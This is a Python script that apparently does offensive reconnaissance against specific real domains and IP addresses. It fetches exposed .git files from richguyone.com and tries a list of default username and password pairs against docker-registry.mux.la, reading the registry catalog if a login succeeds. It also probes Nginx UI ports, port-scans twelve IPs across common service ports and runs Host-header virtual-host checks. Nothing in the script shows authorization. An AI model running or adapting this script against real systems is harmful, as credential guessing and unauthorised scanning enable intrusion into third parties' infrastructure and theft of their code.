import json,subprocess,base64,socket,ssl,concurrent.futures as cf,re,sys
UA={'User-Agent':'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126 Safari/537.36'}
def http(url,host=None,method='GET',timeout=15,hdr=None,auth=None,raw=False):
    cmd=['curl','-sk','--max-time',str(timeout),'-X',method,'-D','-','-H','User-Agent: Mozilla/5.0 (X11; Linux x86_64) Chrome/126']
    if host: cmd+=['-H','Host: '+host]
    if hdr:
        for k,v in hdr.items(): cmd+=['-H',f'{k}: {v}']
    if auth: cmd+=['-u',auth]
    cmd.append(url)
    r=subprocess.run(cmd,capture_output=True)
    out=r.stdout
    if raw: return out
    s=out.decode('utf-8','replace')
    m=re.search(r'HTTP/\S+ (\d+)',s)
    code=m.group(1) if m else '000'
    head,_,body=s.partition('\r\n\r\n')
    t=re.search(r'<title[^>]*>(.*?)</title>',body,re.S)
    return code,len(body),t.group(1).strip()[:80] if t else '',head[:200].replace('\n',' '),body
print('=== 1. richguyone .git via runner IP ===')
for p in ['/.git/HEAD','/.git/config','/.git/refs/heads/main','/.git/packed-refs','/.git/logs/HEAD','/.git/description','/.git/index']:
    c,l,t,h,b=http('https://richguyone.com'+p,timeout=20)
    print(p,c,l,t,'|',b[:120].replace('\n','\\n'))
print('=== 2. docker-registry.mux.la basic-auth attempts ===')
pairs=['admin:admin','admin:password','admin:admin123','admin:changeme','registry:registry','muxla:muxla','muxla:muxla123','docker:docker','root:root','admin:muxla','muxla:admin','admin:123456','registry:password','admin:registry']
for pr in pairs:
    c,l,t,h,b=http('https://docker-registry.mux.la/v2/',auth=pr,timeout=10)
    print(pr,c,l,'|',h[:120])
    if c=='200':
        c2,l2,_,h2,b2=http('https://docker-registry.mux.la/v2/_catalog?n=200',auth=pr,timeout=15)
        print('  CATALOG',c2,l2,b2[:500])
print('=== 3. Nginx UI 38.145.218.130:9000 ===')
for u in ['http://38.145.218.130:9000/','https://38.145.218.130:9000/','http://47.88.78.218:9000/']:
    c,l,t,h,b=http(u,timeout=10)
    print(u,c,l,t,'|',h[:160])
print('=== 4. port matrix ===')
ips=['47.88.78.218','162.35.56.10','38.145.218.130','38.145.220.252','205.209.110.82','121.52.255.246','35.209.141.132','101.33.239.89','193.112.173.152','43.198.49.37','39.96.68.228','206.72.200.6']
ports=[22,80,443,3000,4000,5000,5432,6379,8080,8443,9000,9090,2375,6443,27017,8780,8000,8001,5001,2222]
def pk(a):
    ip,port=a
    s=socket.socket(); s.settimeout(2.0)
    try:
        s.connect((ip,port)); s.close(); return (ip,port)
    except Exception: return None
jobs=[(i,p) for i in ips for p in ports]
res=[]
with cf.ThreadPoolExecutor(max_workers=40) as ex:
    for r in ex.map(pk,jobs):
        if r: res.append(r)
openmap={}
for ip,port in res: openmap.setdefault(ip,[]).append(port)
for ip in ips: print(ip, sorted(openmap.get(ip,[])))
print('=== 5. Host-header vhost matrix on raw IPs ===')
for ip in ['162.35.56.10','205.209.110.82','47.88.78.218']:
    for hn in ['1keys.ai','g.hotkey.top','richguyone.com','apikey.im','gm.harmonysteep.com','nonoai.ai']:
        c,l,t,h,b=http('https://'+ip+'/',host=hn,timeout=8)
        print(ip,hn,c,l,t)
